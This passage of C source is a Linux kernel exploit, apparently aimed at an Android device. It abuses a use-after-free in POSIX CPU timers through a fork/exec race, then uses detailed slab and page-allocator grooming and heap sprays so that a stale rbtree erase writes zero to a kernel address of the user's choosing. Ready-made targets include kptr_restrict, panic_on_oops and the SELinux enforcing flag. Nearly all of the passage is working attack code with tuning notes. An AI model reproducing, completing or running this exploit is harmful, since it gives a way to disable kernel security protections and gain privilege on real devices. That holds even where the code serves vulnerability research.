    g_spray_n = 0;
}

/* ---------------- oracle ---------------- */
static char g_bootid_before[64];

static void read_bootid(char *out, size_t n)
{
    int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY);
    ssize_t r;
    out[0] = 0;
    if (fd < 0)
        return;
    r = read(fd, out, n - 1);
    if (r > 0)
        out[r] = 0;
    close(fd);
}


/* ------------------------------------------------------------------------
 * Route 1 -- demonstrate the UAF without any page reclaim.
 *
 * The victim k_itimer is freed through call_rcu; its slot then sits on
 * posix_timers_cache's freelist.  Allocating a fresh CLOCK_THREAD_CPUTIME_ID
 * timer right afterwards very likely lands on that same slot (LIFO), and arming
 * it puts *real* rbtree pointers into the very node the stale timerqueue_del()
 * is going to erase.  Reaping the held zombie then makes the kernel erase a node
 * that belongs to a different tree -- and cleanup_timerqueue() additionally does
 * "((struct cpu_timer *)node)->head = NULL" and "node->pc = node" on our live
 * timer.
 *
 * Observable, without any kernel log: a set of per-thread CPU timers with
 * distinct sival_int values must each deliver exactly one RT signal.  If the
 * tree got corrupted, either an id is missing / duplicated, or the kernel
 * notices on the way out (WARN_ON_ONCE(RB_EMPTY_NODE) in timerqueue_del, which
 * panics this device if panic_on_warn is set) -- in that case the run ends with
 * a reboot, which is just as much a positive.
 * ---------------------------------------------------------------------- */
#define REUSE_MAX 32
static volatile sig_atomic_t g_rt_seen[REUSE_MAX];
static timer_t g_rt[REUSE_MAX];
static volatile int g_rt_ready, g_rt_burn;
static volatile int g_inject_done, g_inject_rc, g_inject_errno;
static timer_t g_rt_extra;

static void rt_handler(int sig, siginfo_t *si, void *uc)
{
    int id = si->si_value.sival_int;
    (void)sig;
    (void)uc;
    if (id >= 0 && id < REUSE_MAX)
        g_rt_seen[id]++;
}

struct reuse_arg { int n; int ms; };

static void *reuse_thread(void *arg)
{
    struct reuse_arg *a = arg;
    struct sigevent ev;
    struct itimerspec its;
    struct timespec t0, t1;
    int made = 0;

    pin_cpu(5);
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_SIGNAL;
    ev.sigev_signo = SIGRTMIN + 2;
    for (int i = 0; i < a->n && i < REUSE_MAX; i++) {
        ev.sigev_value.sival_int = i;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev, &g_rt[i]) != 0) {
            logf_("  [!] reuse timer_create[%d]: %d\n", i, errno);
            break;
        }
        memset(&its, 0, sizeof(its));
        its.it_value.tv_nsec = (long)a->ms * 1000000L;
        if (timer_settime(g_rt[i], 0, &its, NULL) != 0) {
            logf_("  [!] reuse timer_settime[%d]: %d\n", i, errno);
            break;
        }
        made++;
    }
    logf_("  reuse: %d per-thread CPU timers armed (reused slot hopefully)\n",
          made);
    g_rt_ready = 1;

    while (!g_rt_burn)
        sched_yield();

    /* ---- the discriminating step -------------------------------------
     * The stale erase has already run: it did
     *     ((struct cpu_timer *)node)->head = NULL;
     *     node->pc = node;                 (RB_CLEAR_NODE)
     * on whichever of our timers reused the victim slot, while that node
     * is still this thread's tqhead->rb_root.  Inserting another node now
     * makes timerqueue_add() walk from that self-referencing root, so a
     * corrupted tree either loops forever here (the syscall never returns)
     * or trips a BUG/WARN.  A clean return means no structural damage.
     * ---------------------------------------------------------------- */
    {
        struct sigevent ev2;
        struct itimerspec its2;
        memset(&ev2, 0, sizeof(ev2));
        ev2.sigev_notify = SIGEV_SIGNAL;
        ev2.sigev_signo = SIGRTMIN + 2;
        ev2.sigev_value.sival_int = REUSE_MAX - 1;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev2, &g_rt_extra) == 0) {
            memset(&its2, 0, sizeof(its2));
            its2.it_value.tv_nsec = 2000000L;
            g_inject_rc = timer_settime(g_rt_extra, 0, &its2, NULL);
            g_inject_errno = errno;
        } else {
            g_inject_rc = -1;
            g_inject_errno = errno;
        }
        /* also re-arm an existing node: timerqueue_del + timerqueue_add */
        if (g_rt[0]) {
            struct itimerspec its3;
            memset(&its3, 0, sizeof(its3));
            its3.it_value.tv_nsec = 4000000L;
            timer_settime(g_rt[0], 0, &its3, NULL);
        }
        g_inject_done = 1;
    }

    /* burn our own CPU time so the timers actually expire */
    clock_gettime(CLOCK_MONOTONIC, &t0);
    for (;;) {
        volatile unsigned long x = 0;
        for (int i = 0; i < 200000; i++)
            x += (unsigned long)i;
        clock_gettime(CLOCK_MONOTONIC, &t1);
        if ((t1.tv_sec - t0.tv_sec) * 1000 +
            (t1.tv_nsec - t0.tv_nsec) / 1000000 > 1500)
            break;
    }
    return NULL;
}

/* ---------------- one round ---------------- */
struct round_cfg {
    uint64_t target;   /* address the payload points rb_erase() at */
    uint64_t value;    /* unused: the written value is node->pc, always 0 here */
    int prefill;
    int spray;
    int rcu_wait_ms;
    int keep_zombie_on_miss;
    int dry;           /* trigger only: no drain, no spray, no reclaim window */
    int norefill;      /* skip the slab-deactivation burst */
    int refill;        /* objects in the deactivation burst */
    int stages;        /* spray stages (interleaved with stage_ms sleeps) */
    int stage_ms;
    int skb_socks;     /* AF_UNIX socketpairs per stage */
    int skb_per;       /* datagrams per socket */
    int skb_only;      /* skip the (ineffective) anon-page spray */
    int pushers;       /* timers allocated after the victim to fill its slab */
    int ptmx_total;    /* pty objects to spread over all spray stages (PTMX=1) */
    int tail;          /* prefill timers to free (MED_MSF: only the tail) */
    int msf_pre;       /* AF_INET6 sockets created+joined before the window */
    int msf_slabs;     /* total kmalloc-256 objects to spray (32 = one slab) */
    int msf_stages;    /* spray stages spread over the RCU window */
    int msf_chunks;    /* spaced 58-object chunks to empty isolated slabs */
    int phase3_prefill; /* 1 = phase 3 also frees the previous prefill slab */
    int drain_wait_ms; /* sleep between phase 2 and phase 3 so the
                        * cpu_partial drain precedes the victim's last free */
    int groom;         /* steal+relabel pageblocks before the prefill */
    int retake;        /* diagnostic: timers allocated after the spray */
    int drain;         /* posix slabs allocated+kept before the prefill */
    int pre_pressure;  /* anon pages mapped+touched BEFORE the discard */
    int msf_stage_ms;  /* sleep between stages */
    int demo_reuse;    /* route 1: reuse the freed slot in place and observe */
    int reuse_n;
    int reuse_ms;
};

/* returns 1 = write performed, 0 = trigger missed (retryable), -1 = fatal */
static int run_round(const struct round_cfg *cfg, int idx)
{
    int c2p[2], p2c[2];
    pid_t c;
    pid_t hpid = -1;
    char tag = 0;
    siginfo_t si;
    int st;

    if (pipe(c2p) || pipe(p2c))
        return -1;
    c = fork();
    if (c < 0)
        return -1;
    if (c == 0) {
        close(c2p[0]);
        close(p2c[1]);
        g_fd_to_parent = c2p[1];
        g_fd_from_parent = p2c[0];
        prctl(PR_SET_PDEATHSIG, SIGKILL);
        child_main();
        _exit(0);
    }
    close(c2p[1]);
    close(p2c[0]);

    g_target_tgid = c;
    g_etid = 0;
    g_killed = 0;

    {
        int nvma = -1;

        if (read_all(c2p[0], &nvma, sizeof(nvma)) != 0 || nvma < 0) {
            logf_("round%d: child VMA setup failed (%d)\n", idx, nvma);
            kill(c, SIGKILL);
            waitpid(c, NULL, 0);
            close(c2p[0]);
            close(p2c[1]);
            return 0;
        }
        /* the child is parked right before timer_create(): fill the cache now
         * so the victim lands in a slab made only of our objects */
        groom_pageblocks(cfg->groom);
        g_prefill_n = 0;
        if (cfg->drain > 0) {
            /* drain the order-1..3 UNMOVABLE free lists with posix slabs we keep:
             * the real prefill then has to descend into higher orders, where the
             * pages of a pageblock that was stolen whole (and therefore relabelled
             * UNMOVABLE) live.  These timers double as the guard below the window. */
            logf_("round%d: drain pool %d timers\n", idx, prefill_continue(cfg->drain));
        }
        prefill_continue(cfg->prefill);

        if (read_all(c2p[0], &g_etid, sizeof(g_etid)) != 0 || g_etid <= 0) {
            logf_("round%d: no etid from child\n", idx);
            kill(c, SIGKILL);
            waitpid(c, NULL, 0);
            close(c2p[0]);
            close(p2c[1]);
            return 0;
        }
        /* let the child arm its per-thread CPU timer */
        tag = 'P';
        write_all(p2c[1], &tag, 1);
        if (read_all(c2p[0], &tag, 1) != 0 || tag != 'T') {
            logf_("round%d: child did not arm the timer (tag=%d, vma=%d, etid=%d)\n",
                  idx, tag, nvma, g_etid);
            kill(c, SIGKILL);
            waitpid(c, NULL, 0);
            close(c2p[0]);
            close(p2c[1]);
            return 0;
        }
        if (idx == 0)
            logf_("round%d: %d VMAs fragmented, etid=%d, helpers up\n", idx, nvma,
                  g_etid);
        /* the victim k_itimer is armed: fill its slab and push the active slab
         * away from it (see push_thread) */
        if (cfg->pushers)
            logf_("round%d: %d pushers\n", idx, push_timers(cfg->pushers));
    }

    g_killer_run = 1;
    if (pthread_create(&g_killer_th, NULL, killer_fn, NULL) != 0)
        return -1;

    /* release B into execve() */
    tag = 'G';
    write_all(p2c[1], &tag, 1);

    /* Wait for the group zombie *without* reaping it: the erase we want runs in
     * release_task() -> __exit_signal() -> posix_cpu_timers_exit(), so reaping
     * must not happen before the reclaim is in place.
     *
     * The exec'ing thread is killed by the fatal SIGKILL it took while blocked
     * on exec_mmap()'s killable mmap lock, so it never runs user code again:
     * CLD_KILLED is the success indicator, CLD_EXITED means execve() bailed out
     * before de_thread() and there is no stale node this round. */
    memset(&si, 0, sizeof(si));
    for (;;) {
        if (waitid(P_PID, (id_t)c, &si, WEXITED | WNOWAIT) == 0)
            break;
        if (errno != EINTR)
            break;
    }

    g_killer_run = 0;
    pthread_join(g_killer_th, NULL);
    g_ham_stop = 1;   /* shared with the lockers/hammer of this round */

    if (si.si_code != CLD_KILLED) {
        logf_("round%d: no stale node (code=%d status=%d)\n", idx, si.si_code,
              si.si_status);
        waitpid(c, &st, 0);
        close(c2p[0]);
        close(p2c[1]);
        return 0;
    }

    /* -EINTR is the only failure that happens *after* de_thread(); anything the
     * child managed to report before dying is just diagnostics. */
    {
        char e = 0;
        int fl = fcntl(c2p[0], F_GETFL, 0);
        fcntl(c2p[0], F_SETFL, fl | O_NONBLOCK);
        if (read(c2p[0], &e, 1) == 1 && e == 'X') {
            logf_("round%d: execve failed before de_thread -> no stale node\n",
                  idx);
            waitpid(c, &st, 0);
            close(c2p[0]);
            close(p2c[1]);
            return 0;
        }
        fcntl(c2p[0], F_SETFL, fl);
    }

    logf_("round%d: zombie held, k_itimer freed, node still queued (UAF armed)\n",
          idx);

    if (cfg->demo_reuse) {
        struct sigaction sa;
        pthread_t th;
        struct reuse_arg ra;
        int total = 0, missing = 0, dup = 0;

        memset(&sa, 0, sizeof(sa));
        sa.sa_flags = SA_SIGINFO;
        sa.sa_sigaction = rt_handler;
        sigemptyset(&sa.sa_mask);
        sigaction(SIGRTMIN + 2, &sa, NULL);

        /* let k_itimer_rcu_free() put the victim slot back on the freelist */
        usleep(250000);

        ra.n = cfg->reuse_n;
        ra.ms = cfg->reuse_ms;
        if (pthread_create(&th, NULL, reuse_thread, &ra) != 0) {
            logf_("  [!] reuse thread failed\n");
            waitpid(c, &st, 0);
            return 2;
        }
        while (!g_rt_ready)
            sched_yield();

        /* reap -> release_task -> cleanup_timerqueue() erases the stale node,
         * which is now a live node of the reuse thread's tree */
        logf_("round%d: reaping (erase fires on a live node)\n", idx);
        waitpid(c, &st, 0);

        g_rt_burn = 1;
        for (int w = 0; w < 300 && !g_inject_done; w++)
            usleep(10000);           /* 3 s deadline */
        if (!g_inject_done) {
            logf_("round%d: [+] HUNG: timer_settime never returned after the "
                  "erase -> tqhead is corrupted (UAF demonstrated)\n", idx);
            fflush(stderr);
            return 2;
        }
        logf_("round%d: post-erase insert returned rc=%d errno=%d -> %s\n", idx,
              g_inject_rc, g_inject_rc ? g_inject_errno : 0,
              g_inject_rc ? "insert REJECTED (tree inconsistent)"
                          : "insert OK, no structural damage");
        usleep(1500000);             /* let expiries walk the tree */

        for (int i = 0; i < cfg->reuse_n && i < REUSE_MAX; i++) {
            total += (int)g_rt_seen[i];
            if (g_rt_seen[i] == 0)
                missing++;
            else if (g_rt_seen[i] > 1)
                dup++;
        }
        logf_("round%d: signals total=%d missing=%d duplicated=%d\n", idx,
              total, missing, dup);
        logf_("round%d: %s\n", idx,
              (missing || dup) ? "[+] CORRUPTION OBSERVED (UAF reproduced)"
                               : "[-] all timers fired exactly once");
        /* the reuse thread's tqhead is now the interesting thing: exit so the
         * kernel walks it (a WARN here panics the device if panic_on_warn) */
        logf_("round%d: exiting to make the kernel walk the corrupted tree\n",
              idx);
        fflush(stderr);
        return 2;
    }

    if (cfg->dry) {
        /* Trigger validation only: no drain, no spray.  The stale node is still
         * in a live slab, so any erase it takes is the harmless parent==NULL
         * path. */
        logf_("round%d: dry reap done (no drain, no spray)\n", idx);
        close(c2p[0]);
        close(p2c[1]);
        return 0;
    }

    if (g_verbose)
        dump_slab("zombie");

    /* The victim slab only reaches the buddy allocator once *both* hold:
     *   - k_itimer_rcu_free() has run (call_rcu from release_posix_timer), and
     *   - every other object of that slab (our prefill/pushers) is freed.
     * The relative order of those two events is not deterministic, and SLUB only
     * discards a slab whose inuse drops to 0 *during a free*, so: free, poll the
     * slab count down to the baseline, then offer pages. */
    pin_cpu(5);

    if (g_medium == MED_MSF) {
        long act0 = 0, obj0 = 0, base = -1, now = -1, slab0 = -1, slab1 = -1;
        int made, drained, need, got = 0, waited = 0, sfd, pn, sprayed = 0;

        /* (1) everything that allocates slabs but is not the spray happens
         *     BEFORE the window: create + join the sockets here, and keep a
         *     slabinfo fd open so the window itself never opens a file. */
        made = msf_prepare(cfg->msf_pre);
        sfd = open("/proc/slabinfo", O_RDONLY);
        /* (2) drain kmalloc-256's free objects so that the next allocation is
         *     forced to allocate a brand new slab */
        if (slab_stats("kmalloc-256", &act0, &obj0) == 0)
            drained = msf_apply((int)(obj0 - act0) + 2, cfg->target);
        else
            drained = msf_apply(80, cfg->target);
        logf_("round%d: msf socks=%d (joined=%d want=%d) drain=%d applied=%d\n", idx, made, g_msf_joined, cfg->msf_pre, drained,
              g_msf_slot);

        /* (3) The free schedule.  SLUB rules (all measured with tailtest):
         *
         *  - a full slab taking its first free is pushed *frozen* onto the
         *    per-CPU partial list and is never discarded while frozen;
         *  - that list drains only after more than cpu_partial (13) slab
         *    freezes have been queued;
         *  - after the drain a partially free slab sits unfrozen on the node
         *    partial list, and there the free that drops inuse to 0 *does*
         *    discard it;
         *  - freed slabs that are *adjacent* coalesce in the buddy into bigger
         *    blocks that a same-order request never descends to, so the slabs we
         *    empty must be isolated, with their two order-1 buddies left
         *    allocated.
         *
         * Hence the shape below.  The chunk arithmetic guarantees isolation
         * without knowing the slab phase: 58 consecutive objects always empty
         * exactly one slab (the middle one) while merely *touching* its two
         * neighbours, and consecutive chunks are 116 objects (4 slabs) apart, so
         * no two emptied slabs are adjacent.
         *
         *   phase 1  one object of the victim slab  -> freezes it
         *   phase 2  14 spaced chunks               -> empties 14 isolated slabs
         *            and queues 14+ freezes, i.e. trips the drain that unfreezes
         *            the victim slab as well
         *   phase 3  the rest of the victim slab    -> its last free goes through
         *            the direct discard path, isolated
         *
         * Object-index layout: the victim is allocated right after prefill index
         * PN-1, so the victim slab is contained in [PN-28, PN+28] =
         * prefill PN-29..PN-1 plus pushers 0..28.  pushers 29..89 stay allocated
         * as the guard above, prefill < chunk range as the guard below. */
        /* (2b) anon pressure: the victim slab is about to be discarded into
         * free_area[1][MOVABLE] -- this vendor's can_steal_fallback() never
         * relabels the pageblock.  Drain the MOVABLE order-0 pool and the pcp
         * *before* the discard so the post-discard faults have to descend into
         * free_area[1][MOVABLE]; that list is LIFO, so its head is our freshly
         * freed block and the fault that takes it hands us the UAF object
         * inside a page we own. */
        if (cfg->pre_pressure > 0) {
            int b0 = g_spray_n;
            spray_pages(cfg->target, cfg->pre_pressure);
            logf_("round%d: pre-pressure anon pages=%d (total %d)\n", idx,
                  g_spray_n - b0, g_spray_n);
        }
        pn = g_prefill_n;
        logf_("round%d: window prefill[%d..%d] + push[0..28], %d spaced chunks\n",
              idx, pn - 29, pn - 1, cfg->msf_chunks);
        timer_delete(g_push[0]);                        /* phase 1 */
        for (int c = 0; c < cfg->msf_chunks; c++) {     /* phase 2 */
            /* 58 objects empty exactly one slab; the 58 kept objects in front of
             * every chunk (and in front of the window) are the guard that stops
             * two emptied slabs from merging.  Chunk 0 used to be adjacent to
             * the window and emptied 4 contiguous slabs -> order-3 merge, which
             * no order-1 request ever reaches. */
            int b = pn - 116 - 116 * c;
            for (int i = b; i < b + 58; i++)
                if (i >= 0 && i < pn)
                    timer_delete(g_prefill[i]);
        }
        if (cfg->drain_wait_ms > 0) {
            /* Let the 14 chunk freezes be processed first: unfreeze_partials()
             * runs once more than cpu_partial (13) slabs are queued, and only a
             * slab that is already off the frozen list can be discarded by the
             * free that brings it to inuse==0. */
            usleep((useconds_t)cfg->drain_wait_ms * 1000);
        }
        for (int i = pn - 29; cfg->phase3_prefill && i < pn; i++) /* phase 3 */
            timer_delete(g_prefill[i]);
        for (int i = 1; i < 29 && i < g_push_n; i++)
            timer_delete(g_push[i]);
        g_push_n = 0;    /* 29..89 stay allocated on purpose (guard above) */
        g_guarded = 1;   /* free_prefill() must not touch this round's timers */

        /* (4) the kfree()s are RCU deferred and arrive in batches, and the
         *     discard itself happens inside those callbacks, so spray across the
         *     whole window: every stage that has to allocate a fresh slab takes
         *     whatever is at the head of free_area[1] at that moment. */
        slab_line_fd(sfd, "posix_timers_cache", NULL, NULL, &base);
        {
            int stages = cfg->msf_stages > 0 ? cfg->msf_stages : 1;
            int per = cfg->msf_slabs * 32 / stages;
            int pages = cfg->spray / stages;

            if (per < 8)
                per = 8;
            if (pages < 1)
                pages = 1;
            for (int s = 0; s < stages; s++) {
                long ps = -1, ks = -1;
                got += msf_apply(per, cfg->target);
                /* anonymous page faults are order-0 MOVABLE: every pcp refill
                 * goes through __rmqueue_smallest(0, MOVABLE), and when
                 * free_area[0][MOVABLE] is empty that descends into
                 * free_area[1][MOVABLE] -- which is where a slab page that came
                 * from a MOVABLE pageblock lands when SLUB discards it. */
                if (!cfg->skb_only)
                    sprayed = spray_pages(cfg->target, pages);
                slab_line_fd(sfd, "kmalloc-256", NULL, NULL, &slab1);
                if (s == 0)
                    slab0 = slab1;
                if (g_verbose) {
                    slab_line_fd(sfd, "posix_timers_cache", NULL, NULL, &ps);
                    slab_line_fd(sfd, "kmalloc-256", NULL, NULL, &ks);
                    logf_("  stage%2d posix=%ld kmalloc256=%ld got=%d anon=%d\n",
                          s, ps, ks, got, sprayed);
                }
                if (cfg->msf_stage_ms > 0)
                    usleep((useconds_t)cfg->msf_stage_ms * 1000);
                waited += cfg->msf_stage_ms;
            }
        }
        slab_line_fd(sfd, "posix_timers_cache", NULL, NULL, &now);
        slab_line_fd(sfd, "kmalloc-256", NULL, NULL, &slab1);
        logf_("round%d: %dms window: posix %ld -> %ld, kmalloc256 slabs %ld -> "
              "%ld (new %ld), msf got=%d total=%d\n", idx, waited, base, now,
              slab0, slab1, slab1 - slab0, got, g_msf_slot);

        /* (5) a final burst so that the last discards of the window are also
         *     covered */
        act0 = obj0 = 0;
        if (slab_line_fd(sfd, "kmalloc-256", &act0, &obj0, &slab0) == 0)
            need = (int)(obj0 - act0) + 64;
        else
            need = 128;
        if (need < 8)
            need = 8;
        got = msf_apply(need, cfg->target);
        slab_line_fd(sfd, "kmalloc-256", NULL, NULL, &slab1);
        logf_("round%d: final burst need=%d got=%d kmalloc256 slabs %ld -> %ld "
              "(new %ld) applied total %d anon %d\n", idx, need, got, slab0, slab1,
              slab1 - slab0, g_msf_slot, sprayed);

        /* (6) diagnostic: ask posix_timers_cache itself for fresh slabs.  If the
         *     discarded block went back onto the very order-1 list that cache
         *     allocates from, 29*N new timers raise slabdata by N -- while the
         *     kmalloc-256 spray above did not get it.  That would pin the
         *     failure on free_area selection instead of on coalescing or on
         *     "another process stole the block". */
        if (cfg->retake > 0) {
            long p0 = -1, p1 = -1, p2 = -1;
            int made;

            slab_line_fd(sfd, "posix_timers_cache", NULL, NULL, &p0);
            made = prefill_continue(cfg->retake);
            slab_line_fd(sfd, "posix_timers_cache", NULL, NULL, &p1);
            free_prefill_tail(made);
            usleep(80000);
            slab_line_fd(sfd, "posix_timers_cache", NULL, NULL, &p2);
            logf_("round%d: retake %d timers: posix slabs %ld -> %ld -> %ld "
                  "(alloc delta %ld)\n", idx, made, p0, p1, p2, p1 - p0);
        }

        if (sfd >= 0)
            close(sfd);
    } else {
        free_prefill();
        free_pushers();
        if (g_verbose)
            dump_slab("after-drain");
        /* baseline for this cache is ~77 slabs: wait for the released slabs to
         * really be back in the buddy allocator, not for "roughly there" */
        wait_drain(80, 3000);

        if (!cfg->norefill) {
            refill_free_on_cpu5(cfg->refill);
            if (g_verbose)
                dump_slab("after-refill");
        }

        int n = 0, per = cfg->spray / (cfg->stages ? cfg->stages : 1);
        if (per < 1)
            per = 1;
        ptmx_reset_budget(cfg->ptmx_total, cfg->stages);
        for (int stage = 0; stage < cfg->stages; stage++) {
            skb_spray(cfg->target, cfg->skb_socks, cfg->skb_per);
            if (!cfg->skb_only)
                n = spray_pages(cfg->target, per);
            usleep((useconds_t)cfg->stage_ms * 1000);
        }
        usleep((useconds_t)cfg->rcu_wait_ms * 1000);
        skb_spray(cfg->target, cfg->skb_socks, cfg->skb_per);
        if (!cfg->skb_only)
            n = spray_pages(cfg->target, per);
        logf_("round%d: sprayed %d pages total\n", idx, n);
        if (g_verbose)
            dump_slab("after-spray");
    }

    /* THE REAP.  release_task(victim) -> __exit_signal() ->
     * posix_cpu_timers_exit() -> cleanup_timerqueue() erases the stale node,
     * which now lives in the sprayed page: *(u64 *)target = 0. */
    waitpid(c, &st, 0);
    logf_("round%d: reaped -- erase fired\n", idx);

    {
        int hit = 0;
        for (int w = 0; w < 20; w++) {
            char now[64];
            read_bootid(now, sizeof now);
            if (strcmp(now, g_bootid_before) != 0) {
                logf_("round%d: [+] oracle -> %s", idx, now);
                hit = 1;
                break;
            }
            usleep(50000);
        }
        close(c2p[0]);
        close(p2c[1]);
        return hit;
    }
}

/* ---------------- main ---------------- */
static void usage(void)
{
    fprintf(stderr,
        "t98260 --slide HEX --target WHAT [options]\n"
        "  --target bootid            zero sysctl_bootid[0..7]  (oracle)\n"
        "  --target panic             zero panic_on_oops+panic_timeout\n"
        "  --target kptr              zero kptr_restrict\n"
        "  --target enforcing         zero selinux_state.enforcing word\n"
        "  --target addr:0xADDR       zero that absolute address\n"
        "  --rounds N     (default 6)\n"
        "  --prefill N    (default 2048)\n"
        "  --spray N      (default %d)\n"
        "  --rcu MS       (default 25)\n"
        "  --execed       (internal)\n", SPRAY_PAGES);
}

int main(int argc, char **argv)
{
    uint64_t target = 0;
    struct round_cfg cfg;
    int rounds = 6;
    const char *tw = NULL;
    char before[64], after[64];

    cfg.target = 0;
    cfg.value = 0;
    cfg.prefill = 2048;
    cfg.spray = SPRAY_PAGES;
    cfg.rcu_wait_ms = 25;
    cfg.keep_zombie_on_miss = 1;
    cfg.dry = 0;
    cfg.norefill = 0;
    cfg.refill = 3 * TIMER_OBJS_PER_SLAB;
    cfg.stages = 30;
    cfg.stage_ms = 20;
    cfg.skb_socks = 8;
    cfg.skb_per = 40;
    cfg.skb_only = 0;
    cfg.pushers = 90;
    cfg.ptmx_total = 3900;
    /* Measured on the device (tailtest): freeing <14 slabs' worth of objects
     * leaves every emptied slab frozen on the per-CPU partial list (cpu_partial
     * = 13 objects for a 280-byte cache) and *nothing* is discarded; at 14+
     * slabs put_cpu_partial(drain) fires and the empty slabs go back to the
     * buddy.  464 = 16 slabs of margin. */
    cfg.tail = 464;
    cfg.msf_pre = 400;
    cfg.msf_slabs = 40;
    cfg.msf_stages = 16;
    cfg.msf_chunks = 14;
    cfg.drain_wait_ms = 0;
    cfg.phase3_prefill = 1;
    cfg.groom = 1;
    cfg.retake = 0;
    cfg.drain = 0;
    cfg.pre_pressure = 0;
    cfg.msf_stage_ms = 8;
    cfg.demo_reuse = 0;
    cfg.reuse_n = 8;
    cfg.reuse_ms = 3;

    if (argc > 1 && strcmp(argv[1], "--execed") == 0)
        _exit(0);

    /* medium selection: MSF (default) | SKB=1 | PTMX=1 */
    if (getenv("PTMX"))
        g_medium = MED_PTMX;
    else if (getenv("SKB"))
        g_medium = MED_SKB;

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--slide") && i + 1 < argc)
            g_slide = strtoull(argv[++i], NULL, 0);
        else if (!strncmp(argv[i], "--target", 8) && i + 1 < argc)
            tw = argv[++i];
        else if (!strcmp(argv[i], "--rounds") && i + 1 < argc)
            rounds = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--prefill") && i + 1 < argc)
            cfg.prefill = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--spray") && i + 1 < argc)
            cfg.spray = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--rcu") && i + 1 < argc)
            cfg.rcu_wait_ms = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--dry"))
            cfg.dry = 1;
        else if (!strcmp(argv[i], "--norefill"))
            cfg.norefill = 1;
        else if (!strcmp(argv[i], "--refill") && i + 1 < argc)
            cfg.refill = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--stages") && i + 1 < argc)
            cfg.stages = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--stage-ms") && i + 1 < argc)
            cfg.stage_ms = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--skb-socks") && i + 1 < argc)
            cfg.skb_socks = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--skb-per") && i + 1 < argc)
            cfg.skb_per = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--skb-only"))
            cfg.skb_only = 1;
        else if (!strcmp(argv[i], "--demo-reuse"))
            cfg.demo_reuse = 1;
        else if (!strcmp(argv[i], "--reuse-n") && i + 1 < argc)
            cfg.reuse_n = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--reuse-ms") && i + 1 < argc)
            cfg.reuse_ms = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--pushers") && i + 1 < argc)
            cfg.pushers = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--ptmx-total") && i + 1 < argc)
            cfg.ptmx_total = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--tail") && i + 1 < argc)
            cfg.tail = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--msf-pre") && i + 1 < argc)
            cfg.msf_pre = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--msf-slabs") && i + 1 < argc)
            cfg.msf_slabs = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--groom") && i + 1 < argc)
            cfg.groom = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--msf-stages") && i + 1 < argc)
            cfg.msf_stages = atoi(argv[++i]);
        /* --msf-chunks 0 disables phase 2, so the only slab that can still be
         * discarded is the victim's: the posix slab count then answers "did
         * phase 3 empty and discard the victim slab" directly. */
        else if (!strcmp(argv[i], "--msf-chunks") && i + 1 < argc)
            cfg.msf_chunks = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--drain-wait") && i + 1 < argc)
            cfg.drain_wait_ms = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--phase3-prefill") && i + 1 < argc)
            cfg.phase3_prefill = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--pre-pressure") && i + 1 < argc)
            cfg.pre_pressure = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--drain") && i + 1 < argc)
            cfg.drain = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--retake") && i + 1 < argc)
            cfg.retake = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--msf-stage-ms") && i + 1 < argc)
            cfg.msf_stage_ms = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--poison"))
            g_poison = 0xdead000000001000ULL;
        else if (!strcmp(argv[i], "--poisonall"))
            g_poison_all = 1;
        else if (!strcmp(argv[i], "--gdelay") && i + 1 < argc)
            g_kill_delay_us = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--vmavec") && i + 1 < argc)
            g_vma_count = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--value") && i + 1 < argc)
            cfg.value = strtoull(argv[++i], NULL, 0);
        else if (!strcmp(argv[i], "-q"))
            g_verbose = 0;
        else {
            usage();
            return 2;
        }
    }

    if (!g_slide) {
        fprintf(stderr, "need --slide (solve it with _work/dev/perfips + "
                        "_work/py/solve_slide4.py)\n");
        return 2;
    }

    if (tw) {
        if (!strcmp(tw, "bootid"))
            target = KERN_TEXT + g_slide + OFF_SYSCTL_BOOTID;
        else if (!strcmp(tw, "panic"))
            target = KERN_TEXT + g_slide + OFF_PANIC_ON_OOPS;  /* +0x1c too */
        else if (!strcmp(tw, "kptr"))
            target = KERN_TEXT + g_slide + OFF_KPTR_RESTRICT;
        else if (!strcmp(tw, "enforcing"))
            target = KERN_TEXT + g_slide + OFF_SELINUX_STATE;
        else if (!strncmp(tw, "addr:", 5))
            target = strtoull(tw + 5, NULL, 0);
        else {
            fprintf(stderr, "unknown --target %s\n", tw);
            usage();
            return 2;
        }
    }
    if (!target && !cfg.dry && !cfg.demo_reuse) {
        usage();
        return 2;
    }

    setvbuf(stdout, NULL, _IONBF, 0);
    {
        /* one page shared across fork() and the CLONE_VM helpers */
        void *sh = mmap(NULL, PAGE, PROT_READ | PROT_WRITE,
                        MAP_SHARED | MAP_ANONYMOUS, -1, 0);
        if (sh == MAP_FAILED) {
            fprintf(stderr, "shared page: %d\n", errno);
            return 2;
        }
        g_ham = sh;
        g_ham_stop = 0;
    }
    prctl(PR_SET_THP_DISABLE, 1, 0, 0, 0);
    /* keep the process resident: we hold many pages/threads */
    {
        struct rlimit rl = { RLIM_INFINITY, RLIM_INFINITY };
        setrlimit(RLIMIT_MEMLOCK, &rl);
        setrlimit(RLIMIT_NOFILE, &rl);
        setrlimit(RLIMIT_NPROC, &rl);
    }

    cfg.target = target;

